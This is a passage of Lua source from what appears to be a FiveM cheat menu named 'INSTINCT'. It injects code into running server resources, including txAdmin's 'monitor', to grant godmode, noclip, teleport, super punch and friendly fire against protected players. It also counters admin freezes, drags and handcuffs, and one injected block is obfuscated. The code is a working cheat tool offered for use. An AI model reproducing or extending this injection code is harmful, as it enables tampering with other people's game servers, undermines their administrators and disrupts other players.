                                                        startCoords = GetEntityCoords(PlayerPedId())
                                                    end

                                                    if IsControlJustReleased(0, peakKeyID) and startCoords then
                                                        SetEntityCoordsNoOffset(PlayerPedId(), startCoords.x, startCoords.y, startCoords.z, false, false, false)
                                                        startCoords = nil
                                                    end

                                                    Wait(0)
                                                end
                                                _G.PeakThreadRunning = false
                                            end)
                                        end
                                    end
                                end, "typeable")
                            end
                        },
                        { type = "divider", label = "Toggles" },
                        {
                            type = "checkbox",
                            label = "No Ragdoll",
                            checked = false,
                            desc = "This will prevent you from being ragdolled from admins or cheaters.",
                            onSelect = function(checked)
                                if checked then
                                    executeCode('any', [[
                                        if _G.NoRagdollThread then return end

                                        _G.NoRagdoll = true
                                        _G.NoRagdollThread = CreateThread(function()
                                            while _G.NoRagdoll do
                                                Wait(0)
                                                local ped = PlayerPedId()
                                                if DoesEntityExist(ped) and not IsEntityDead(ped) then
                                                    SetPedCanRagdoll(ped, false)
                                                    ClearPedTasks(ped)
                                                    SetEntityProofs(ped, false, true, false, false, false, false, true, false)
                                                end
                                            end
                                            _G.NoRagdollThread = nil
                                        end)
                                    ]])
                                else
                                    executeCode('any', [[
                                        _G.NoRagdoll = false

                                        local ped = PlayerPedId()
                                        if DoesEntityExist(ped) and not IsEntityDead(ped) then
                                            SetPedCanRagdoll(ped, true)
                                            SetEntityProofs(ped, false, false, false, false, false, false, false, false)
                                        end
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Anti-Freeze",
                            checked = false,
                            desc = "This will prevent you from being frozen.",
                            onSelect = function(checked)
                                if checked then
                                    executeCode('any', [[
                                        _G.AntiFreeze = true
                                        CreateThread(function()
                                            while _G.AntiFreeze do
                                                local ped = PlayerPedId()
                                                if IsEntityPositionFrozen(ped) then
                                                    FreezeEntityPosition(ped, false)
                                                    ClearPedTasksImmediately(ped)
                                                end
                                                SetPlayerControl(PlayerId(), true, 0)
                                                Wait(1)
                                            end
                                        end)
                                    ]])
                                else
                                    executeCode('any', [[ _G.AntiFreeze = false ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Anti-VDM",
                            checked = false,
                            desc = "Disables vehicle collision with you",
                            onSelect = function(checked)
                                if checked then
                                    Injection('any', [[
                                        _G.AntiVDMEnabled = true
                                        CreateThread(function()
                                            while _G.AntiVDMEnabled do
                                                local pCoords = GetEntityCoords(PlayerPedId())
                                                for _, vehicle in ipairs(GetGamePool("CVehicle")) do
                                                    if DoesEntityExist(vehicle) then
                                                        local vCoords = GetEntityCoords(vehicle)
                                                        local dist = #(pCoords - vCoords)
                                                        if dist <= 50.0 then
                                                            SetEntityNoCollisionEntity(vehicle, PlayerPedId(), true)
                                                        end
                                                    end
                                                end
                                                Wait(0)
                                            end
                                        end)
                                    ]])
                                    INSTINCT:Notify("success", "INSTINCT", "Anti VDM Enabled (Fallback)", 3000)
                                else
                                    Injection('any', [[
                                        _G.AntiVDMEnabled = false
                                    ]])
                                    INSTINCT:Notify("error", "INSTINCT", "Anti VDM Disabled (Fallback)", 3000)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Anti-Collision",
                            checked = false,
                            desc = "Disables collision",
                            onSelect = function(checked)
                                if checked then
                                    executeCode('any', [[
                                        _G.NoCollision = true
                                        CreateThread(function()
                                            local ped = PlayerPedId()
                                            while _G.NoCollision do
                                                SetEntityCollision(ped, false, false)
                                                SetEntityInvincible(ped, true)

                                                local pos = GetEntityCoords(ped)
                                                local rayStart = vector3(pos.x, pos.y, pos.z + 1.0)
                                                local rayEnd = vector3(pos.x, pos.y, pos.z - 10.0)
                                                local rayHandle = StartShapeTestRay(rayStart.x, rayStart.y, rayStart.z, rayEnd.x, rayEnd.y, rayEnd.z, -1, ped, 7)
                                                local _, hit, hitPos, _, _ = GetShapeTestResult(rayHandle)

                                                if not hit then
                                                    SetEntityCoordsNoOffset(ped, pos.x, pos.y, pos.z + 1.0, false, false, false)
                                                elseif pos.z < hitPos.z + 0.5 then
                                                    SetEntityCoordsNoOffset(ped, pos.x, pos.y, hitPos.z + 0.5, false, false, false)
                                                end

                                                Wait(10)
                                            end

                                            SetEntityCollision(ped, true, true)
                                            SetEntityInvincible(ped, false)
                                        end)
                                    ]])
                                else
                                    executeCode('any', [[ _G.NoCollision = false ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Anti-Drag",
                            checked = false,
                            desc = "Prevents being dragged",
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw('any', [[
                                        if AntiDrag == nil then AntiDrag = false end
                                        AntiDrag = true

                                        CreateThread(function()
                                            while AntiDrag do
                                                local ped = PlayerPedId()
                                                if IsEntityAttached(ped) then
                                                    DetachEntity(ped, true, false)
                                                end
                                                ClearPedSecondaryTask(ped)
                                                SetEnableHandcuffs(ped, false)
                                                if DoesEntityExist(Handcuffs) then DeleteEntity(Handcuffs) end
                                                if DoesEntityExist(handcuff) then DeleteEntity(handcuff) end
                                                FreezeEntityPosition(ped, false)
                                                Wait(200)
                                            end
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw('any', [[ AntiDrag = false ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Anti-Attach",
                            checked = false,
                            desc = "Anti Attach ped/vehicles etc",
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw('any', [[
                                        _G.AntiAttach = true
                                        CreateThread(function()
                                            while _G.AntiAttach do
                                                Wait(350)
                                                local ped = PlayerPedId()
                                                if DoesEntityExist(ped) then
                                                    if IsEntityAttachedToAnyObject(ped) or IsEntityAttachedToAnyVehicle(ped) or IsEntityAttachedToAnyPed(ped) or IsEntityAttachedToAnyEntity(ped) then
                                                        DetachEntity(ped, true, false)
                                                    end
                                                end
                                            end
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw('any', [[ _G.AntiAttach = false ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Passive Mode",
                            checked = false,
                            desc = "Cant shoot players/players cant shoot you",
                            onSelect = function(checked)
                                if checked then
                                    SetPedConfigFlag(PlayerPedId(), 423, true)
                                else
                                    SetPedConfigFlag(PlayerPedId(), 423, false)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Friendly Fire",
                            checked = false,
                            desc = "You will kill other player's using passive mode",
                            onSelect = function(checked)
                                if checked then
                                    executeCode('any', [[
                                        local playerPed = PlayerPedId()
                                        SafeRunNative(NetworkSetFriendlyFireOption, true)
                                        SafeRunNative(SetCanAttackFriendly, playerPed, true, true)
                                        SafeRunNative(DisablePlayerFiring, playerPed, false)
                                        EnableAllControlActions(0)
                                        EnableAllControlActions(1)

                                        for _, playerId in ipairs(GetActivePlayers()) do
                                            local targetPed = GetPlayerPed(playerId)
                                            if targetPed ~= playerPed then
                                                SafeRunNative(SetPedConfigFlag, targetPed, 2, false)
                                                SafeRunNative(SetPedConfigFlag, targetPed, 423, false)
                                                SafeRunNative(SetPedConfigFlag, targetPed, 425, false)
                                            end
                                        end
                                    ]])
                                else
                                    executeCode('any', [[
                                        local playerPed = PlayerPedId()
                                        SafeRunNative(NetworkSetFriendlyFireOption, false)
                                        SafeRunNative(SetCanAttackFriendly, playerPed, false, false)
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Infinite Stamina",
                            checked = false,
                            desc = "This will enable Infinite Stamina.",
                            onSelect = function(checked)
                                if checked then
                                    INSTINCT:Notify("success", "INSTINCT", "Infinite Stamina On", 3000)
                                    executeCode('monitor', [[
                                        infiniteStamina = true
                                        SafeRunNative(CreateThread, function()
                                            while infiniteStamina do
                                                SafeRunNative(ResetPlayerStamina, PlayerId())
                                                Wait(30)
                                            end
                                        end)
                                    ]])
                                else
                                    INSTINCT:Notify("error", "INSTINCT", "Infinite Stamina Off", 3000)
                                    executeCode('monitor', [[ infiniteStamina = false ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Super Punch",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    executeCode('monitor', [[
                                        superPunch = true
                                        SafeRunNative(CreateThread, function()
                                            while superPunch do
                                                SafeRunNative(SetWeaponDamageModifier, GetHashKey('WEAPON_UNARMED'), 500.0)
                                                Wait(0)
                                            end
                                        end)
                                    ]])
                                else
                                    executeCode('monitor', [[
                                        superPunch = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Fast Punch",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    Injection('monitor', [[
                                        _G.FastPunchEnabled = true
                                        CreateThread(function()
                                            while _G.FastPunchEnabled do
                                                Wait(750)
                                                local ped = PlayerPedId()
                                                if IsPedOnFoot(ped) and not IsPedInAnyVehicle(ped, false) and GetSelectedPedWeapon(ped) == GetHashKey("WEAPON_UNARMED") then
                                                    if IsControlPressed(0, 24) or IsControlPressed(0, 257) then
                                                        Wait(750)
                                                        ClearPedTasksImmediately(ped)
                                                    end
                                                end
                                            end
                                        end)
                                    ]])
                                    INSTINCT:Notify("success", "INSTINCT", "Fast Punch Enabled (Fallback)", 3000)
                                else
                                    Injection('monitor', [[
                                        _G.FastPunchEnabled = false
                                    ]])
                                    INSTINCT:Notify("error", "INSTINCT", "Fast Punch Disabled (Fallback)", 3000)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Auto Teleport To Waypoint",
                            checked = false,
                            onSelect = function(checked)
                                _G.AutoTeleport = checked

                                if checked then
                                    CreateThread(function()
                                        while _G.AutoTeleport do
                                            if IsWaypointActive() then
                                                executeCode('monitor', [[
                                                    SafeRunNative(TriggerEvent, 'txcl:tpToWaypoint')
                                                ]])
                                                self:Notify("info", "INSTINCT", "Auto Teleporting...", 2000)
                                                while IsWaypointActive() and _G.AutoTeleport do
                                                    Wait(1000)
                                                end
                                            end

                                            Wait(500)
                                        end
                                    end)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Solo Session",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResource2(AsThreadNs, 'any', [[
                                        if _G.InstinctSoloSessionThread then return end
                                        _G.InstinctSoloSessionThread = true
                                        NetworkStartSoloTutorialSession()
                                        _G.InstinctSoloSessionThread = CreateThread(function()
                                            while _G.InstinctSoloSessionThread do Wait(1000) end
                                            NetworkEndTutorialSession()
                                            _G.InstinctSoloSessionThread = nil
                                        end)
                                    ]])
                                else
                                    MachoInjectResource2(AsThreadNs, 'any', [[
                                        _G.InstinctSoloSessionThread = false
                                        CreateThread(function()
                                            while _G.InstinctSoloSessionThread do Wait(50) end
                                            _G.InstinctSoloSessionThread = nil
                                        end)
                                    ]])
                                end
                            end
                        },
                        { type = "divider", label = "txAdmin Options" },
                        { type = "checkbox", label = "txAdmin Player IDs", checked = false, desc = "This will toggle txAdmin Player ids.",
                            onSelect = function(checked)
                                setTxAdminIds(checked)
                            end
                        },
                        { type = "scrollable", value = 1, values = { "none", "noclip", "superjump", "godmode" }, label = "txAdmin Mode", desc = "Set txAdmin player mode",
                            onSelect = function(value)
                                setTxAdminMode(value)
                            end
                        },
                        { icon = "", type = "button", label = "txAdmin Heal",
                            onSelect = function()
                                executeCode('monitor', [[
                                    SafeRunNative(TriggerEvent, 'txcl:heal', -1)
                                ]])
                            end
                        },
                        { label = 'txAdmin Teleport To Waypoint', desc = "this will teleport you to waypoint", type = 'button',
                            onSelect = function()
                                executeCode('monitor', [[
                                    SafeRunNative(TriggerEvent, 'txcl:tpToWaypoint')
                                ]])
                            end
                        },
                        { label = 'txAdmin Fix Vehicle', desc = "this will fix your car", type = 'button',
                            onSelect = function()
                                executeCode('monitor', [[
                                    SafeRunNative(TriggerEvent, 'txcl:vehicle:fix')
                                ]])
                            end
                        },
                    }
                },
                {
                    label = "Wardrobe",
                    tabs = {
                        { icon = "", type = "scrollable", value = 1, values = { "Random" }, label = "Outfit", desc = "Apply a preset outfit",
                            onSelect = function(value)
                                if value == "Random" then
                                    Injection("any", [[
                                        local function UxrKYLp378()
                                            local UwEsDxCfVbGtHy = PlayerPedId
                                            local FdSaQwErTyUiOp = GetNumberOfPedDrawableVariations
                                            local QwAzXsEdCrVfBg = SetPedComponentVariation
                                            local LkJhGfDsAqWeRt = SetPedHeadBlendData
                                            local MnBgVfCdXsZaQw = SetPedHairColor
                                            local RtYuIoPlMnBvCx = GetNumHeadOverlayValues
                                            local TyUiOpAsDfGhJk = SetPedHeadOverlay
                                            local ErTyUiOpAsDfGh = SetPedHeadOverlayColor
                                            local DfGhJkLzXcVbNm = ClearPedProp

                                            local function PqLoMzNkXjWvRu(component, exclude)
                                                local ped = UwEsDxCfVbGtHy()
                                                local total = FdSaQwErTyUiOp(ped, component)
                                                if total <= 1 then return 0 end
                                                local choice = exclude
                                                while choice == exclude do
                                                    choice = math.random(0, total - 1)
                                                end
                                                return choice
                                            end

                                            local function OxVnBmCxZaSqWe(component)
                                                local ped = UwEsDxCfVbGtHy()
                                                local total = FdSaQwErTyUiOp(ped, component)
                                                return total > 1 and math.random(0, total - 1) or 0
                                            end

                                            local ped = UwEsDxCfVbGtHy()

                                            QwAzXsEdCrVfBg(ped, 11, PqLoMzNkXjWvRu(11, 15), 0, 2)
                                            QwAzXsEdCrVfBg(ped, 6, PqLoMzNkXjWvRu(6, 15), 0, 2)
                                            QwAzXsEdCrVfBg(ped, 8, 15, 0, 2)
                                            QwAzXsEdCrVfBg(ped, 3, 0, 0, 2)
                                            QwAzXsEdCrVfBg(ped, 4, OxVnBmCxZaSqWe(4), 0, 2)

                                            local face = math.random(0, 45)
                                            local skin = math.random(0, 45)
                                            LkJhGfDsAqWeRt(ped, face, skin, 0, face, skin, 0, 1.0, 1.0, 0.0, false)

                                            local hairMax = FdSaQwErTyUiOp(ped, 2)
                                            local hair = hairMax > 1 and math.random(0, hairMax - 1) or 0
                                            QwAzXsEdCrVfBg(ped, 2, hair, 0, 2)
                                            MnBgVfCdXsZaQw(ped, 0, 0)

                                            local brows = RtYuIoPlMnBvCx(2)
                                            TyUiOpAsDfGhJk(ped, 2, brows > 1 and math.random(0, brows - 1) or 0, 1.0)
                                            ErTyUiOpAsDfGh(ped, 2, 1, 0, 0)

                                            DfGhJkLzXcVbNm(ped, 0)
                                            DfGhJkLzXcVbNm(ped, 1)
                                        end

                                        UxrKYLp378()
                                    ]])
                                end
                            end
                        },
                        { type = "divider", label = "Ped Options" },
                        {
                            type = "scrollable",
                            label = "Freemode",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "Freemode Male", "Freemode Female"
                            },
                            onSelect = function(value)
                                MachoInjectResourceRaw("any", ([[
                                    local selected = "%s"
                                    local pedModel = nil

                                    if selected == "Freemode Male" then pedModel = "mp_m_freemode_01"
                                    elseif selected == "Freemode Female" then pedModel = "mp_f_freemode_01"
                                    end

                                    if pedModel then
                                        local modelHash = GetHashKey(pedModel)
                                        RequestModel(modelHash)
                                        while not HasModelLoaded(modelHash) do
                                            Wait(0)
                                        end

                                        SetPlayerModel(PlayerId(), modelHash)
                                        SetModelAsNoLongerNeeded(modelHash)

                                        local playerPed = PlayerPedId()
                                        SetPedDefaultComponentVariation(playerPed)
                                        SetPedRandomComponentVariation(playerPed, true)
                                        SetPedRandomProps(playerPed)
                                        SetEntityInvincible(playerPed, false)
                                        ClearPedTasksImmediately(playerPed)
                                    end
                                ]]):format(value))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Peds",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "Michael", "Franklin", "Trevor", "Lamar", "Jimmy", "Amanda", "Tracey", "Ron", "Wade", "Dave Norton", 
                                "Steve Haines", "Devin Weston", "Floyd", "Chef", "Lester", "Chop", "Brad", 
                                "Police Officer Male", "Police Officer Female", "SWAT", "Sheriff Male", "Sheriff Female",
                                "Highway Cop", "FIB Male", "FIB Female", "Paramedic", "Firefighter", "Doctor",
                                "Construction Worker", "Pilot Male", "Pilot Female", "Business Male", "Business Female",
                                "Street Dealer", "Gang Male 1", "Gang Male 2", "Gang Female 1", "Ballas 1", "Ballas 2", "Ballas Female",
                                "Families 1", "Families 2", "Vagos 1", "Vagos 2", "Lost MC 1", "Lost MC 2", "Lost MC Female",
                                "Army Soldier", "Marine 1", "Marine 2", "Prisoner Male", "Prison Guard", "Cop Undercover",
                                "Security Guard", "Janitor", "Hobo Male", "Hobo Female", "Prostitute 1", "Prostitute 2",
                                "Beach Male", "Beach Female", "Tourist Male", "Tourist Female", "Skater", "Hipster Male", "Hipster Female",
                                "Bouncer", "Shopkeeper", "Chef", "Bartender", "Waiter", "Mechanic", "Taxi Driver", "Gardener", "Farmer",
                                "Dock Worker", "Trash Worker", "Postal Worker", "Bus Driver", "Pilot", "Air Hostess",
                                "Cop Traffic", "Cop Detective", "Agent", "Reporter", "News Cameraman",
                                "Hunter", "Hiker Male", "Hiker Female", "Golfer Male", "Golfer Female", "Tennis Player Male", "Tennis Player Female"
                            },
                            onSelect = function(value)
                                MachoInjectResourceRaw("any", ([[
                                    local selected = "%s"
                                    local pedModel = nil

                                    if selected == "Michael" then pedModel = "player_zero"
                                    elseif selected == "Franklin" then pedModel = "player_one"
                                    elseif selected == "Trevor" then pedModel = "player_two"
                                    elseif selected == "Lamar" then pedModel = "ig_lamardavis"
                                    elseif selected == "Jimmy" then pedModel = "ig_jimmydisanto"
                                    elseif selected == "Amanda" then pedModel = "ig_amandatownley"
                                    elseif selected == "Tracey" then pedModel = "ig_tracydisanto"
                                    elseif selected == "Ron" then pedModel = "ig_ronsch"
                                    elseif selected == "Wade" then pedModel = "ig_wade"
                                    elseif selected == "Dave Norton" then pedModel = "ig_davenorton"
                                    elseif selected == "Steve Haines" then pedModel = "ig_stevehains"
                                    elseif selected == "Devin Weston" then pedModel = "ig_devin"
                                    elseif selected == "Floyd" then pedModel = "ig_floyd"
                                    elseif selected == "Chef" then pedModel = "ig_chef"
                                    elseif selected == "Lester" then pedModel = "ig_lestercrest"
                                    elseif selected == "Chop" then pedModel = "a_c_chop"
                                    elseif selected == "Brad" then pedModel = "ig_brad"
                                    elseif selected == "Police Officer Male" then pedModel = "s_m_y_cop_01"
                                    elseif selected == "Police Officer Female" then pedModel = "s_f_y_cop_01"
                                    elseif selected == "SWAT" then pedModel = "s_m_y_swat_01"
                                    elseif selected == "Sheriff Male" then pedModel = "s_m_y_sheriff_01"
                                    elseif selected == "Sheriff Female" then pedModel = "s_f_y_sheriff_01"
                                    elseif selected == "Highway Cop" then pedModel = "s_m_y_hwaycop_01"
                                    elseif selected == "FIB Male" then pedModel = "s_m_m_fibsec_01"
                                    elseif selected == "FIB Female" then pedModel = "s_f_m_fiboffice_02"
                                    elseif selected == "Paramedic" then pedModel = "s_m_m_paramedic_01"
                                    elseif selected == "Firefighter" then pedModel = "s_m_y_fireman_01"
                                    elseif selected == "Doctor" then pedModel = "s_m_m_doctor_01"
                                    elseif selected == "Construction Worker" then pedModel = "s_m_y_construct_01"
                                    elseif selected == "Pilot Male" then pedModel = "s_m_m_pilot_02"
                                    elseif selected == "Pilot Female" then pedModel = "s_f_y_airhostess_01"
                                    elseif selected == "Business Male" then pedModel = "s_m_y_business_01"
                                    elseif selected == "Business Female" then pedModel = "s_f_y_business_01"
                                    elseif selected == "Street Dealer" then pedModel = "g_m_y_mexgoon_02"
                                    elseif selected == "Gang Male 1" then pedModel = "g_m_y_ballaorig_01"
                                    elseif selected == "Gang Male 2" then pedModel = "g_m_y_ballasout_01"
                                    elseif selected == "Gang Female 1" then pedModel = "g_f_y_ballas_01"
                                    elseif selected == "Ballas 1" then pedModel = "g_m_y_ballaeast_01"
                                    elseif selected == "Ballas 2" then pedModel = "g_m_y_ballasout_01"
                                    elseif selected == "Ballas Female" then pedModel = "g_f_y_ballas_01"
                                    elseif selected == "Families 1" then pedModel = "g_m_y_famca_01"
                                    elseif selected == "Families 2" then pedModel = "g_m_y_famdnf_01"
                                    elseif selected == "Vagos 1" then pedModel = "g_m_y_mexgoon_01"
                                    elseif selected == "Vagos 2" then pedModel = "g_m_y_mexgoon_03"
                                    elseif selected == "Lost MC 1" then pedModel = "g_m_y_lost_01"
                                    elseif selected == "Lost MC 2" then pedModel = "g_m_y_lost_02"
                                    elseif selected == "Lost MC Female" then pedModel = "g_f_y_lost_01"
                                    elseif selected == "Army Soldier" then pedModel = "s_m_y_marine_01"
                                    elseif selected == "Marine 1" then pedModel = "s_m_y_marine_02"
                                    elseif selected == "Marine 2" then pedModel = "s_m_y_marine_03"
                                    elseif selected == "Prisoner Male" then pedModel = "s_m_y_prismuscl_01"
                                    elseif selected == "Prison Guard" then pedModel = "s_m_m_prisguard_01"
                                    elseif selected == "Cop Undercover" then pedModel = "s_m_m_ciasec_01"
                                    elseif selected == "Security Guard" then pedModel = "s_m_m_security_01"
                                    elseif selected == "Janitor" then pedModel = "s_m_m_janitor"
                                    elseif selected == "Hobo Male" then pedModel = "a_m_m_tramp_01"
                                    elseif selected == "Hobo Female" then pedModel = "a_f_m_tramp_01"
                                    elseif selected == "Prostitute 1" then pedModel = "s_f_y_hooker_01"
                                    elseif selected == "Prostitute 2" then pedModel = "s_f_y_hooker_02"
                                    elseif selected == "Beach Male" then pedModel = "a_m_y_beach_01"
                                    elseif selected == "Beach Female" then pedModel = "a_f_y_beach_01"
                                    elseif selected == "Tourist Male" then pedModel = "a_m_y_tourist_01"
                                    elseif selected == "Tourist Female" then pedModel = "a_f_y_tourist_01"
                                    elseif selected == "Skater" then pedModel = "a_m_y_skater_01"
                                    elseif selected == "Hipster Male" then pedModel = "a_m_y_hipster_01"
                                    elseif selected == "Hipster Female" then pedModel = "a_f_y_hipster_01"
                                    elseif selected == "Bouncer" then pedModel = "s_m_m_bouncer_01"
                                    elseif selected == "Shopkeeper" then pedModel = "mp_m_shopkeep_01"
                                    elseif selected == "Chef" then pedModel = "s_m_y_chef_01"
                                    elseif selected == "Bartender" then pedModel = "s_m_y_barman_01"
                                    elseif selected == "Waiter" then pedModel = "s_m_y_waiter_01"
                                    elseif selected == "Mechanic" then pedModel = "s_m_y_xmech_02"
                                    elseif selected == "Taxi Driver" then pedModel = "s_m_m_trucker_01"
                                    elseif selected == "Gardener" then pedModel = "s_m_m_gardener_01"
                                    elseif selected == "Farmer" then pedModel = "a_m_m_farmer_01"
                                    elseif selected == "Dock Worker" then pedModel = "s_m_y_dockwork_01"
                                    elseif selected == "Trash Worker" then pedModel = "s_m_y_garbage"
                                    elseif selected == "Postal Worker" then pedModel = "s_m_m_postal_01"
                                    elseif selected == "Bus Driver" then pedModel = "s_m_o_busker_01"
                                    elseif selected == "Pilot" then pedModel = "s_m_m_pilot_01"
                                    elseif selected == "Air Hostess" then pedModel = "s_f_y_airhostess_01"
                                    elseif selected == "Cop Traffic" then pedModel = "s_m_y_hwaycop_01"
                                    elseif selected == "Cop Detective" then pedModel = "s_m_m_ciasec_01"
                                    elseif selected == "Agent" then pedModel = "s_m_m_fiboffice_02"
                                    elseif selected == "Reporter" then pedModel = "s_f_y_scrubs_01"
                                    elseif selected == "News Cameraman" then pedModel = "s_m_m_pilot_02"
                                    elseif selected == "Hunter" then pedModel = "a_m_m_hillbilly_02"
                                    elseif selected == "Hiker Male" then pedModel = "a_m_m_hiker_01"
                                    elseif selected == "Hiker Female" then pedModel = "a_f_m_hiker_01"
                                    elseif selected == "Golfer Male" then pedModel = "a_m_m_golfer_01"
                                    elseif selected == "Golfer Female" then pedModel = "a_f_m_golfer_01"
                                    elseif selected == "Tennis Player Male" then pedModel = "a_m_m_tennis_01"
                                    elseif selected == "Tennis Player Female" then pedModel = "a_f_m_tennis_01"
                                    end

                                    if pedModel then
                                        local modelHash = GetHashKey(pedModel)
                                        RequestModel(modelHash)
                                        while not HasModelLoaded(modelHash) do
                                            Wait(0)
                                        end

                                        SetPlayerModel(PlayerId(), modelHash)
                                        SetModelAsNoLongerNeeded(modelHash)

                                        local playerPed = PlayerPedId()
                                        SetPedDefaultComponentVariation(playerPed)
                                        SetPedRandomComponentVariation(playerPed, true)
                                        SetPedRandomProps(playerPed)
                                        SetEntityInvincible(playerPed, false)
                                        ClearPedTasksImmediately(playerPed)
                                    end
                                ]]):format(value))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Animal Peds",
                            scrollType = "onEnter",
                            value = 1,
                            values = { 
                                "Boar", "Cat", "Chicken", "Chimp", "Cow", "Coyote", "Crow", 
                                "Deer", "Dolphin", "Fish", "Hen", "Humpback", "Husky", 
                                "Killer Whale", "Mountain Lion", "Pig", "Pigeon", "Poodle", 
                                "Pug", "Poodle", "Rabbit", "Rat", "Retriever", "Rhesus Monkey",
                                "Rottweiler", "Seagull", "Shepherd", "Stingray", "Tiger Shark", 
                                "Hammerhead Shark", "Cow", "Cat2", "Chickenhawk", "Cormorant",
                                "Coyote2", "Chimp2", "Boar2", "Deer2", "Fish2", "Husky2",
                                "Pug2", "Poodle2", "Retriever2", "Shepherd2", "Rat2", "Rabbit2",
                                "Dolphin2", "Killer Whale2", "Mountain Lion2", "Pig2", "Seagull2",
                                "Stingray2", "Tiger Shark2", "Hammerhead Shark2"
                            },
                            onSelect = function(value)
                                MachoInjectResourceRaw("any", ([[
                                    local selected = "%s"
                                    local pedModel = nil

                                    if selected == "Boar" then
                                        pedModel = "a_c_boar"
                                    elseif selected == "Cat" then
                                        pedModel = "a_c_cat_01"
                                    elseif selected == "Chicken" then
                                        pedModel = "a_c_hen"
                                    elseif selected == "Chimp" then
                                        pedModel = "a_c_chimp"
                                    elseif selected == "Cow" then
                                        pedModel = "a_c_cow"
                                    elseif selected == "Coyote" then
                                        pedModel = "a_c_coyote"
                                    elseif selected == "Crow" then
                                        pedModel = "a_c_crow"
                                    elseif selected == "Deer" then
                                        pedModel = "a_c_deer"
                                    elseif selected == "Dolphin" then
                                        pedModel = "a_c_dolphin"
                                    elseif selected == "Fish" then
                                        pedModel = "a_c_fish"
                                    elseif selected == "Hen" then
                                        pedModel = "a_c_hen"
                                    elseif selected == "Humpback" then
                                        pedModel = "a_c_humpback"
                                    elseif selected == "Husky" then
                                        pedModel = "a_c_husky"
                                    elseif selected == "Killer Whale" then
                                        pedModel = "a_c_killerwhale"
                                    elseif selected == "Mountain Lion" then
                                        pedModel = "a_c_mtlion"
                                    elseif selected == "Pig" then
                                        pedModel = "a_c_pig"
                                    elseif selected == "Pigeon" then
                                        pedModel = "a_c_pigeon"
                                    elseif selected == "Poodle" then
                                        pedModel = "a_c_poodle"
                                    elseif selected == "Pug" then
                                        pedModel = "a_c_pug"
                                    elseif selected == "Rabbit" then
                                        pedModel = "a_c_rabbit_01"
                                    elseif selected == "Rat" then
                                        pedModel = "a_c_rat"
                                    elseif selected == "Retriever" then
                                        pedModel = "a_c_retriever"
                                    elseif selected == "Rhesus Monkey" then
                                        pedModel = "a_c_rhesus"
                                    elseif selected == "Rottweiler" then
                                        pedModel = "a_c_rottweiler"
                                    elseif selected == "Seagull" then
                                        pedModel = "a_c_seagull"
                                    elseif selected == "Shepherd" then
                                        pedModel = "a_c_shepherd"
                                    elseif selected == "Stingray" then
                                        pedModel = "a_c_stingray"
                                    elseif selected == "Tiger Shark" then
                                        pedModel = "a_c_sharktiger"
                                    elseif selected == "Hammerhead Shark" then
                                        pedModel = "a_c_sharkhammer"
                                    elseif selected == "Chickenhawk" then
                                        pedModel = "a_c_chickenhawk"
                                    elseif selected == "Cormorant" then
                                        pedModel = "a_c_cormorant"
                                    else
                                        pedModel = nil
                                    end

                                    if pedModel then
                                        local modelHash = GetHashKey(pedModel)
                                        RequestModel(modelHash)
                                        while not HasModelLoaded(modelHash) do
                                            Wait(0)
                                        end

                                        SetPlayerModel(PlayerId(), modelHash)
                                        SetModelAsNoLongerNeeded(modelHash)

                                        local playerPed = PlayerPedId()
                                        SetPedDefaultComponentVariation(playerPed)
                                        SetPedRandomComponentVariation(playerPed, true)
                                        SetPedRandomProps(playerPed)
                                        SetEntityInvincible(playerPed, false)
                                        ClearPedTasksImmediately(playerPed)
                                    end
                                ]]):format(value))
                            end
                        },
                        { type = "divider", label = "Outfit Cycler" },
                        {
                            type = "scrollable",
                            label = "Hat",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedPropDrawableVariations(ped, 0)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    local ped = PlayerPedId()
                                    ClearPedProp(ped, 0)
                                    SetPedPropIndex(ped, 0, tonumber(%s), 0, true)
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Mask",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedDrawableVariations(ped, 1)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    SetPedComponentVariation(PlayerPedId(), 1, tonumber(%s), 0, 0)
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Shirt",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedDrawableVariations(ped, 11)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    SetPedComponentVariation(PlayerPedId(), 11, tonumber(%s), 0, 0)
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Jacket",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()

